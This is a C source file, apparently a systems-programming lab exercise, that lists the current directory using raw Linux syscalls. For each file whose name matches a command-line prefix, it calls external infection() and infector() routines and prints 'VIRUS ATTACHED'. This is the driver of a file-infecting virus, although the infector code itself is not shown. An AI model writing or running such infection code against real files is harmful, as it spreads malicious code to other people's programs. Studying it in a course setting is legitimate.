#include "Util.h"
#define SYS_GETDENTS 141
#define SYS_WRITE 4
#define SYS_EXIT 1
#define SYS_OPEN 5
#define SYS_CLOSE 6
#define STDOUT 1

extern int system_call(int syscall_number, ...);
extern void infector(char *filename);
extern void infection(void);

struct linux_dirent
{
    unsigned long d_ino;
    unsigned long d_off;
    unsigned short d_reclen;
    char d_name[];
};

int main(int argc, char **argv)
{
    char *prefix = 0;
    char buf[10000];
    int fd, nread, offset;
    struct linux_dirent *d;
    int i;
    for (i = 1; i < argc; i++)
    {
        if (argv[i][0] == '-' && argv[i][1] == 'a')
        {
            prefix = argv[i]+2;
        }
    }

    /* open current directory */
    fd = system_call(SYS_OPEN, ".", 0, 0);
    if (fd < 0)
        system_call(SYS_EXIT, 0x55, 0, 0);

    /* read directory entries */
    nread = system_call(SYS_GETDENTS, fd, buf, 10000);
    if (nread < 0)
        system_call(SYS_EXIT, 0x55, 0, 0);

    offset = 0;
    while (offset < nread)
    {
        d = (struct linux_dirent *)(buf + offset);
        char *name = d->d_name;
        system_call(SYS_WRITE, STDOUT, name, strlen(name));
        char *virusMSG = " VIRUS ATTACHED ";
        char n = '\n';

        if (prefix && strncmp(name, prefix,strlen(prefix)) == 0) 
        {
            system_call(SYS_WRITE, STDOUT, virusMSG, 15);
            infection();
            infector(name); 
        }

        system_call(SYS_WRITE, STDOUT, &n, 1);
        offset += d->d_reclen;
    }

    system_call(SYS_CLOSE, fd, 0, 0);
    system_call(SYS_EXIT, 0, 0, 0);
    return 0;
}